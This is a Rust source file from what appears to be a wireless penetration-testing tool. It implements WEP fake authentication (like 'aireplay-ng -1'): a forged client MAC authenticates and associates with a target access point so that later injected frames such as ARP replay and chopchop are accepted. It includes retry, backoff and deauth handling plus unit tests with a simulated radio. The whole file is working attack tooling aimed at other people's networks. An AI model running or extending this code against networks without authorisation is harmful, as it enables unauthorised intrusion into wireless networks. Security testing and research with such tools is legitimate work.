//! WEP fake authentication (`aireplay-ng -1`) (`campaigns/wep/fake_auth.py`):
//! Open-System auth + association as a forged STA so the AP accepts the
//! frames we inject (ARP replay, chopchop). Generates no IVs itself; it's
//! the gate the rest of the WEP suite needs.
//!
//! Lazy: [`WepFakeAuth::start`] only registers an RX watcher for the AP's
//! auth/assoc/deauth replies to our MAC; it does not authenticate. A TX path
//! calls [`WepFakeAuth::ensure_associated`] when it has something to send,
//! which runs the auth+assoc exchange (3 tries, backoff) and flips back to
//! unassociated on a deauth/disassoc so the next call re-auths. The STA MAC
//! is set by the campaign (chosen for the card + active monitor).
//!
//! Typed differences (plan §41.9): the baseline holds the live interface and
//! runs on one asyncio loop; here the leased [`RadioInterface`] is passed per
//! call (the campaign thread owns the lease), the exchange is blocking on
//! that thread, and the shared state lives behind an
//! [`Arc<Mutex<Inner>>`][std::sync::Mutex] because the Phase 6 RX thread
//! delivers replies into it. The baseline's `asyncio.Lock` serialization of
//! concurrent auth rounds degenerates to the single campaign thread itself.

use std::sync::Arc;
use std::sync::Mutex;
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use wifit3_protocol::auth_assoc::{assoc_req, auth_req, status_description};
use wifit3_protocol::deauth::reason_description;
use wifit3_protocol::mac::{mac_to_str, random_client_mac, str_to_mac};
use wifit3_protocol::packet::{Packet, PacketBody};
use wifit3_types::models::AccessPoint;
use wifit3_wireless::radio::RadioInterface;

use super::EngineLog;
use crate::treelog;

/// Silent auth rounds per [`WepFakeAuth::ensure_associated`] episode.
const MAX_ATTEMPTS: usize = 3;
/// Seconds between a failed episode and the next attempt.
const FAIL_BACKOFF: Duration = Duration::from_secs(5);
/// Let the AP process Auth before Assoc lands (the baseline's 0.1s sleep).
const AUTH_TO_ASSOC_GAP: Duration = Duration::from_millis(100);
/// Assoc-reply poll interval (the baseline's 0.05s sleeps).
const RX_POLL: Duration = Duration::from_millis(50);

/// Where the fake-auth state machine stands. The baseline uses the strings
/// `idle|ready|authenticating|associated|failed`; here they are typed.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum FakeAuthPhase {
    #[default]
    Idle,
    Ready,
    Authenticating,
    Associated,
    Failed,
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct FakeAuthStats {
    pub associations: u64,
    pub reactive_reauths: u64,
}

/// The state the RX callback and the campaign thread share.
#[derive(Debug)]
struct Inner {
    active: bool,
    phase: FakeAuthPhase,
    assoc_ok: bool,
    fail_reason: Option<String>,
    /// Epoch seconds until the next re-auth attempt (post-failure backoff).
    next_reauth_at: Option<f64>,
    /// Whether we've logged the CURRENT failure episode.
    announced_failure: bool,
    stats: FakeAuthStats,
}

fn epoch_now() -> f64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|elapsed| elapsed.as_secs_f64())
        .unwrap_or_default()
}

/// On-demand Open-System fake-auth against one WEP AP.
pub struct WepFakeAuth {
    target: AccessPoint,
    bssid_bytes: [u8; 6],
    source_mac: [u8; 6],
    assoc_timeout: Duration,
    log: Option<EngineLog>,
    inner: Arc<Mutex<Inner>>,
    subscription: Option<u64>,
}

impl WepFakeAuth {
    pub fn new(
        target: AccessPoint,
        source_mac: Option<[u8; 6]>,
        assoc_timeout: Duration,
        log: Option<EngineLog>,
    ) -> Self {
        let bssid_bytes = str_to_mac(&target.bssid.to_string()).expect("target bssid");
        Self {
            target,
            bssid_bytes,
            source_mac: source_mac
                .unwrap_or_else(|| random_client_mac().expect("random client mac")),
            assoc_timeout,
            log,
            inner: Arc::new(Mutex::new(Inner {
                active: false,
                phase: FakeAuthPhase::Idle,
                assoc_ok: false,
                fail_reason: None,
                next_reauth_at: None,
                announced_failure: false,
                stats: FakeAuthStats::default(),
            })),
            subscription: None,
        }
    }

    // ---- Lifecycle ----------------------------------------------------------

    /// Register the RX watcher for the AP's replies to us. Does NOT
    /// authenticate (lazy).
    pub fn start(&mut self, iface: &mut dyn RadioInterface) {
        {
            let mut inner = self.inner.lock().unwrap();
            if inner.active {
                return;
            }
            inner.active = true;
            inner.stats = FakeAuthStats::default();
            inner.phase = FakeAuthPhase::Ready;
            inner.fail_reason = None;
            inner.next_reauth_at = None;
            inner.announced_failure = false;
        }
        // The campaign registers our STA MAC with the array (drop-filter);
        // we only watch RX here.
        let state = Arc::clone(&self.inner);
        let source_mac = self.source_mac;
        let id = iface
            .register_rx_callback(Arc::new(move |pkt: Packet| rx_reply(&state, source_mac, pkt)));
        self.subscription = Some(id);
        tracing::info!(
            "[WEP-FakeAuth] Listening for {} as {} (lazy auth)",
            self.target.bssid,
            mac_to_str(&self.source_mac)
        );
    }

    /// Tear down the RX filter and drop the YOU client.
    pub fn stop(&mut self, iface: &mut dyn RadioInterface) -> FakeAuthStats {
        let stats = {
            let mut inner = self.inner.lock().unwrap();
            if !inner.active {
                return inner.stats;
            }
            inner.active = false;
            inner.phase = FakeAuthPhase::Idle;
            inner.next_reauth_at = None;
            inner.stats
        };
        if let Some(id) = self.subscription.take() {
            iface.unregister_rx_callback(id);
        }
        tracing::info!(
            "[WEP-FakeAuth] Stopped: {} assoc(s), {} reactive re-auth(s).",
            stats.associations,
            stats.reactive_reauths
        );
        stats
    }

    pub fn is_active(&self) -> bool {
        self.inner.lock().unwrap().active
    }

    pub fn phase(&self) -> FakeAuthPhase {
        self.inner.lock().unwrap().phase
    }

    pub fn associated(&self) -> bool {
        self.inner.lock().unwrap().assoc_ok
    }

    pub fn fail_reason(&self) -> Option<String> {
        self.inner.lock().unwrap().fail_reason.clone()
    }

    pub fn stats(&self) -> FakeAuthStats {
        self.inner.lock().unwrap().stats
    }

    pub fn source_mac(&self) -> [u8; 6] {
        self.source_mac
    }

    /// Drop our associated belief so the next [`WepFakeAuth::ensure_associated`]
    /// re-auths.
    pub fn request_reauth(&self) {
        let mut inner = self.inner.lock().unwrap();
        if inner.phase == FakeAuthPhase::Associated {
            inner.stats.reactive_reauths += 1;
            inner.phase = FakeAuthPhase::Ready;
            inner.assoc_ok = false;
        }
    }

    // ---- On-demand association ----------------------------------------------

    /// Guarantee we're associated before a TX path transmits.
    pub fn ensure_associated(&mut self, iface: &mut dyn RadioInterface) -> bool {
        if !self.inner.lock().unwrap().active {
            return false;
        }
        if self.inner.lock().unwrap().phase == FakeAuthPhase::Associated {
            return true;
        }
        if self.in_backoff() {
            return false;
        }
        // The baseline re-checks under its asyncio.Lock; the single campaign
        // thread is the serialization point here (typed difference).
        self.try_associate(iface)
    }

    fn in_backoff(&self) -> bool {
        let inner = self.inner.lock().unwrap();
        inner.phase == FakeAuthPhase::Failed
            && inner.next_reauth_at.is_some_and(|at| epoch_now() < at)
    }

    /// Up to [`MAX_ATTEMPTS`] silent auth rounds.
    fn try_associate(&mut self, iface: &mut dyn RadioInterface) -> bool {
        for _ in 0..MAX_ATTEMPTS {
            if !self.inner.lock().unwrap().active {
                return false;
            }
            if self.auth_round(iface) {
                let announced = {
                    let mut inner = self.inner.lock().unwrap();
                    inner.phase = FakeAuthPhase::Associated;
                    inner.fail_reason = None;
                    inner.next_reauth_at = None;
                    inner.stats.associations += 1;
                    let announced = inner.announced_failure;
                    inner.announced_failure = false;
                    announced
                };
                if announced {
                    self.log_line(treelog::branch(&format!(
                        "Fake-Auth recovered [dim](associated as {})[/dim]",
                        mac_to_str(&self.source_mac)
                    )));
                }
                return true;
            }
        }

        // All attempts failed. Back off and log once per episode.
        let (fail_reason, announced) = {
            let mut inner = self.inner.lock().unwrap();
            inner.phase = FakeAuthPhase::Failed;
            if inner.fail_reason.is_none() {
                inner.fail_reason = Some("no Assoc resp".to_string());
            }
            inner.next_reauth_at = Some(epoch_now() + FAIL_BACKOFF.as_secs_f64());
            let announced = !inner.announced_failure;
            inner.announced_failure = true;
            (inner.fail_reason.clone().unwrap_or_default(), announced)
        };
        if announced {
            self.log_line(treelog::branch(&format!(
                "{} [dim]({fail_reason}; retry in {}s)[/dim]",
                treelog::on_orange("Fake-Auth failed"),
                FAIL_BACKOFF.as_secs()
            )));
        }
        false
    }

    /// One Auth → Assoc exchange; true iff the AP accepted us.
    fn auth_round(&mut self, iface: &mut dyn RadioInterface) -> bool {
        if iface.current_channel() != self.target.channel
            && iface.set_channel(self.target.channel).is_err()
        {
            // The baseline lets a set_channel error propagate into the retry;
            // a failed round retries identically here.
            return false;
        }
        {
            let mut inner = self.inner.lock().unwrap();
            inner.phase = FakeAuthPhase::Authenticating;
            inner.assoc_ok = false;
        }

        let _ = iface.send_no_wait(&auth_req(&self.bssid_bytes, &self.source_mac));
        thread::sleep(AUTH_TO_ASSOC_GAP); // let the AP process Auth before Assoc lands
        let ssid =
            self.target.ssid_bytes.as_ref().map(|bytes| bytes.as_bytes()).unwrap_or_default();
        let _ = iface.send_no_wait(&assoc_req(
            &self.bssid_bytes,
            &self.source_mac,
            ssid,
            &[],
            i32::from(self.target.channel.get()),
            None,
            self.target.last_beacon_frame.as_deref(),
        ));

        let deadline = Instant::now() + self.assoc_timeout;
        while Instant::now() < deadline {
            let inner = self.inner.lock().unwrap();
            if !inner.active {
                return false;
            }
            if inner.assoc_ok {
                return true;
            }
            drop(inner);
            thread::sleep(RX_POLL);
        }
        self.inner.lock().unwrap().assoc_ok
    }

    fn log_line(&mut self, message: String) {
        if let Some(log) = &self.log {
            log(message);
        }
    }

    // Test support (the baseline's tests set `fa.state` / `fa.next_reauth_at`
    // directly and leave the engine started; the replay/chopchop tests force
    // the same phases, active included so `ensure_associated` reaches the
    // phase checks instead of the inactive guard).
    #[cfg(test)]
    pub(crate) fn testing_force_associated(&self) {
        let mut inner = self.inner.lock().unwrap();
        inner.active = true;
        inner.phase = FakeAuthPhase::Associated;
        inner.assoc_ok = true;
    }

    #[cfg(test)]
    pub(crate) fn testing_force_failed_backoff(&self) {
        let mut inner = self.inner.lock().unwrap();
        inner.active = true;
        inner.phase = FakeAuthPhase::Failed;
        inner.next_reauth_at = Some(epoch_now() + 60.0);
    }
}

/// React to the AP's typed auth/assoc-resp/deauth replies addressed to our
/// MAC (the baseline's `_rx_cb`, running on the Phase 6 RX thread).
fn rx_reply(state: &Mutex<Inner>, source_mac: [u8; 6], pkt: Packet) {
    let mut inner = state.lock().unwrap();
    if !inner.active {
        return;
    }
    if pkt.base.raw.get(4..10) != Some(&source_mac) {
        return; // Addr1 (dest) must be us
    }
    match &pkt.body {
        PacketBody::AssocResponse { status } => {
            if *status == Some(0) {
                inner.assoc_ok = true;
            } else if let Some(status) = *status {
                inner.fail_reason = Some(format!(
                    "Assoc rejected (status {status}: {})",
                    status_description(Some(status))
                ));
            }
        }
        PacketBody::Auth { status, .. } => {
            if !matches!(status, None | Some(0)) {
                inner.fail_reason = Some(format!(
                    "Auth rejected (status {}: {})",
                    status.unwrap_or_default(),
                    status_description(*status)
                ));
            }
        }
        PacketBody::Deauth { reason } => {
            // We got kicked
            let kind = if pkt.base.type_label == "disassoc" { "disassoc" } else { "deauth" };
            let reason_label =
                reason.map(|code| code.to_string()).unwrap_or_else(|| "None".to_string());
            inner.fail_reason =
                Some(format!("{kind} (reason {reason_label}: {})", reason_description(*reason)));
            if inner.phase == FakeAuthPhase::Associated {
                inner.stats.reactive_reauths += 1;
            }
            inner.phase = FakeAuthPhase::Ready;
            inner.assoc_ok = false;
            inner.next_reauth_at = None;
        }
        _ => {}
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::BTreeMap;
    use std::sync::atomic::{AtomicU64, Ordering};

    use wifit3_protocol::parser::WlanFrameParser;
    use wifit3_types::newtypes::{Bssid, Channel};
    use wifit3_wireless::radio::RxCallback;

    const SELF_MAC: [u8; 6] = [0x02, 0x00, 0x00, 0x00, 0x00, 0x01];
    const BSSID: &str = "11:22:33:44:55:66";
    const BSSID_BYTES: [u8; 6] = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66];

    // ----- the fake radio (the baseline's mocked WlanInterface) ----------------

    /// A recording interface with a deliverable RX subscription list: tests
    /// push parsed frames through `deliver` exactly where the baseline calls
    /// the registered callback directly.
    #[derive(Clone, Default)]
    struct FakeIface {
        sent: Arc<Mutex<Vec<Vec<u8>>>>,
        subs: Arc<Mutex<BTreeMap<u64, RxCallback>>>,
        next_id: Arc<AtomicU64>,
        channel: Arc<Mutex<Channel>>,
    }

    impl FakeIface {
        fn new() -> Self {
            Self {
                sent: Arc::new(Mutex::new(Vec::new())),
                subs: Arc::new(Mutex::new(BTreeMap::new())),
                next_id: Arc::new(AtomicU64::new(1)),
                channel: Arc::new(Mutex::new(Channel::new(6))),
            }
        }
        fn sent(&self) -> Vec<Vec<u8>> {
            self.sent.lock().unwrap().clone()
        }
        fn sub_count(&self) -> usize {
            self.subs.lock().unwrap().len()
        }
        fn deliver(&self, pkt: Packet) {
            for callback in self.subs.lock().unwrap().values() {
                callback(pkt.clone());
            }
        }
    }

    impl RadioInterface for FakeIface {
        fn current_channel(&self) -> Channel {
            *self.channel.lock().unwrap()
        }
        fn set_channel(&mut self, channel: Channel) -> std::io::Result<()> {
            *self.channel.lock().unwrap() = channel;
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> std::io::Result<()> {
            self.sent.lock().unwrap().push(frame.to_vec());
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> std::io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, callback: RxCallback) -> u64 {
            let id = self.next_id.fetch_add(1, Ordering::SeqCst);
            self.subs.lock().unwrap().insert(id, callback);
            id
        }
        fn unregister_rx_callback(&mut self, id: u64) {
            self.subs.lock().unwrap().remove(&id);
        }
    }

    // ----- fixtures (the baseline's _fa / _fa_live / frame builders) ----------

    fn target() -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        ap.channel = Channel::new(6);
        ap.ssid = Some("WepNet".to_string());
        ap
    }

    fn collector() -> (Arc<Mutex<Vec<String>>>, EngineLog) {
        let lines: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let sink_lines = lines.clone();
        (lines, Arc::new(move |message: String| sink_lines.lock().unwrap().push(message)))
    }

    fn fake_auth(assoc_timeout: Duration, log: Option<EngineLog>) -> WepFakeAuth {
        WepFakeAuth::new(target(), Some(SELF_MAC), assoc_timeout, log)
    }

    fn mgmt(subtype: u8, dest: [u8; 6], body: &[u8]) -> Vec<u8> {
        let fc0 = (subtype << 4) & 0xF0; // type=mgmt(0)
        let mut frame = vec![fc0, 0x00, 0x00, 0x00];
        frame.extend_from_slice(&dest);
        frame.extend_from_slice(&BSSID_BYTES);
        frame.extend_from_slice(&BSSID_BYTES);
        frame.extend_from_slice(&[0x00, 0x00]);
        frame.extend_from_slice(body);
        frame
    }

    fn assoc_resp(dest: [u8; 6], status: u16) -> Vec<u8> {
        let mut body = vec![0x11, 0x00]; // capability 0x0011 (LE)
        body.extend_from_slice(&status.to_le_bytes());
        body.extend_from_slice(&[0x01, 0xc0]);
        mgmt(0x01, dest, &body)
    }

    fn auth_resp(dest: [u8; 6], status: u16) -> Vec<u8> {
        let mut body = vec![0x00, 0x00, 0x02, 0x00];
        body.extend_from_slice(&status.to_le_bytes());
        mgmt(0x0b, dest, &body)
    }

    fn deauth(dest: [u8; 6]) -> Vec<u8> {
        mgmt(0x0c, dest, &[0x07, 0x00])
    }

    fn parse(frame: &[u8]) -> Packet {
        WlanFrameParser::parse_80211_frame(frame, -40).expect("frame parses")
    }

    // ----- RX state machine (test_wep_fake_auth.py) ----------------------------

    #[test]
    fn rx_assoc_resp_success_marks_associated() {
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_secs(1), None);
        fa.start(&mut iface);
        iface.deliver(parse(&assoc_resp(SELF_MAC, 0)));
        assert!(fa.associated());
    }

    #[test]
    fn rx_assoc_resp_rejected_records_reason() {
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_secs(1), None);
        fa.start(&mut iface);
        iface.deliver(parse(&assoc_resp(SELF_MAC, 12)));
        assert!(!fa.associated());
        assert!(fa.fail_reason().expect("reason").contains("status 12"));
    }

    #[test]
    fn rx_ignores_frames_for_other_macs() {
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_secs(1), None);
        fa.start(&mut iface);
        iface.deliver(parse(&assoc_resp([0xaa; 6], 0)));
        assert!(!fa.associated());
    }

    #[test]
    fn rx_auth_reject_records_reason() {
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_secs(1), None);
        fa.start(&mut iface);
        iface.deliver(parse(&auth_resp(SELF_MAC, 1)));
        assert!(fa.fail_reason().expect("reason").contains("Auth rejected"));
    }

    #[test]
    fn rx_deauth_drops_association() {
        // A Deauth drops our 'associated' belief (→ Ready) so the NEXT
        // ensure_associated() re-auths, no eager re-auth from the RX handler.
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_secs(1), None);
        fa.start(&mut iface);
        {
            // The baseline pre-sets state = "associated" (the RX callback
            // only flips assoc_ok; _try_associate owns the phase).
            let mut inner = fa.inner.lock().unwrap();
            inner.phase = FakeAuthPhase::Associated;
            inner.assoc_ok = true;
        }
        iface.deliver(parse(&deauth(SELF_MAC)));
        assert_eq!(fa.phase(), FakeAuthPhase::Ready);
        assert!(!fa.associated());
        assert_eq!(fa.stats().reactive_reauths, 1);
        assert!(fa.fail_reason().expect("reason").starts_with("deauth "));
    }

    #[test]
    fn rx_disassoc_reported_as_disassoc() {
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_secs(1), None);
        fa.start(&mut iface);
        iface.deliver(parse(&mgmt(0x0a, SELF_MAC, &[0x08, 0x00])));
        // (the frame above never marked us associated; the reactive counter
        // stays 0 — the baseline test pre-sets state, here the drop path is
        // what matters)
        assert!(fa.fail_reason().expect("reason").starts_with("disassoc "));
        assert_eq!(fa.phase(), FakeAuthPhase::Ready);
    }

    // ----- lazy on-demand association ------------------------------------------

    #[test]
    fn start_arms_without_authenticating() {
        // The headline of the lazy redesign: start() only arms us (registers
        // the RX watcher); it sends NO auth/assoc frames until
        // ensure_associated() is called.
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_secs(1), None);
        fa.start(&mut iface);
        assert_eq!(fa.phase(), FakeAuthPhase::Ready);
        assert!(iface.sent().is_empty());
        fa.stop(&mut iface);
    }

    #[test]
    fn ensure_associated_fast_path_when_already_associated() {
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_secs(1), None);
        fa.start(&mut iface);
        {
            // Already associated (the phase _try_associate would have set).
            let mut inner = fa.inner.lock().unwrap();
            inner.phase = FakeAuthPhase::Associated;
            inner.assoc_ok = true;
        }
        assert!(fa.ensure_associated(&mut iface));
        assert!(iface.sent().is_empty()); // no auth round needed
    }

    #[test]
    fn ensure_associated_retries_3x_then_fails_once() {
        let (lines, log) = collector();
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_millis(10), Some(log));
        fa.start(&mut iface);

        assert!(!fa.ensure_associated(&mut iface));
        assert_eq!(fa.phase(), FakeAuthPhase::Failed);
        assert_eq!(iface.sent().len(), 6); // 3 silent attempts × (auth + assoc)
        assert_eq!(lines.lock().unwrap().iter().filter(|line| line.contains("failed")).count(), 1);

        // Within the post-failure backoff: immediate false, no new attempts/log.
        assert!(!fa.ensure_associated(&mut iface));
        assert_eq!(iface.sent().len(), 6);
        assert_eq!(lines.lock().unwrap().iter().filter(|line| line.contains("failed")).count(), 1);
    }

    #[test]
    fn ensure_associated_logs_recovery_after_a_failure() {
        let (lines, log) = collector();
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_millis(400), Some(log));
        fa.start(&mut iface);
        {
            // A previous episode failed and was announced; the backoff elapsed.
            let mut inner = fa.inner.lock().unwrap();
            inner.phase = FakeAuthPhase::Failed;
            inner.announced_failure = true;
            inner.next_reauth_at = Some(0.0);
        }
        // The AP answers this time (the baseline patches _auth_round; here the
        // reply arrives through the real RX path from another thread).
        let deliver_iface = iface.clone();
        thread::spawn(move || {
            thread::sleep(Duration::from_millis(150));
            deliver_iface.deliver(parse(&assoc_resp(SELF_MAC, 0)));
        });

        assert!(fa.ensure_associated(&mut iface));
        assert_eq!(fa.phase(), FakeAuthPhase::Associated);
        assert!(lines.lock().unwrap().iter().any(|line| line.contains("recovered")));
    }

    // ----- lifecycle wiring ------------------------------------------------------

    #[test]
    fn start_stop_wiring() {
        let mut iface = FakeIface::new();
        let mut fa = fake_auth(Duration::from_millis(50), None);

        fa.start(&mut iface);
        assert!(fa.is_active());
        // Fake-auth is radio-only now: it wires the RX filter; the YOU-client
        // self-MAC is registered by WepCampaign via the array.
        assert_eq!(iface.sub_count(), 1);

        let stats = fa.stop(&mut iface);
        assert!(!fa.is_active());
        assert_eq!(iface.sub_count(), 0);
        assert_eq!(stats.associations, 0);
    }
}
